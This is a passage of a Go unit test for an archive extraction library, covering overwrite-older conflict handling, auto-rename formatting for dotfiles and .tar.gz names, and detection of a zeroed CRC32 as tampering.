		t.Fatal(err)
	}
	_ = os.Chtimes(existingPath, newerTime, newerTime)

	// OverwriteOlder must skip an older incoming entry while overwriting with a newer entry.
	rw, err := NewRootWriter(dest, RootWriterOptions{Policy: ConflictPolicyOverwriteOlder})
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	if err := rw.ConsumeEntry(ctx, &vfs.Entry{
		Path:             "report.pdf",
		UncompressedSize: 8,
		ModTime:          olderTime,
		Mode:             0o644,
	}, strings.NewReader("old-arch")); err != nil {
		t.Fatal(err)
	}
	if err := rw.Finalize(ctx); err != nil {
		t.Fatal(err)
	}
	got, _ := os.ReadFile(existingPath)
	if string(got) != "existing-disk" {
		t.Fatalf("OverwriteOlder unexpectedly replaced newer disk file with older entry: %q", string(got))
	}

	// AutoRenameNew should handle dotfiles and compound .tar.gz extensions cleanly.
	dot := formatAutoRenameCandidate(".env", 1)
	if dot != ".env (1)" {
		t.Fatalf("expected '.env (1)', got %q", dot)
	}
	targz := formatAutoRenameCandidate("release/pkg.tar.gz", 2)
	if targz != "release/pkg (2).tar.gz" {
		t.Fatalf("expected 'release/pkg (2).tar.gz', got %q", targz)
	}

	// Zero-CRC tampering detection: EntryFlagHasCRC32 with CRC32 == 0 must detect mismatch!
	sink := &parallelAuditSink{
		totalTargets:  1,
		maxTotalBytes: 64 << 30,
		maxBombRatio:  200,
	}
	if err := sink.ConsumeEntry(ctx, &vfs.Entry{
		ID:               0,
		Path:             "tampered.txt",
		UncompressedSize: 5,
		CRC32:            0,
		Flags:            vfs.EntryFlagHasCRC32,
		Mode:             0o644,
	}, strings.NewReader("hello")); err != nil {
		t.Fatal(err)
	}
	if len(sink.rows) != 1 || sink.rows[0].Status != "CRC_MISMATCH" {
		t.Fatalf("expected CRC_MISMATCH for EntryFlagHasCRC32 with zero CRC32, got %+v", sink.rows)
	}
}
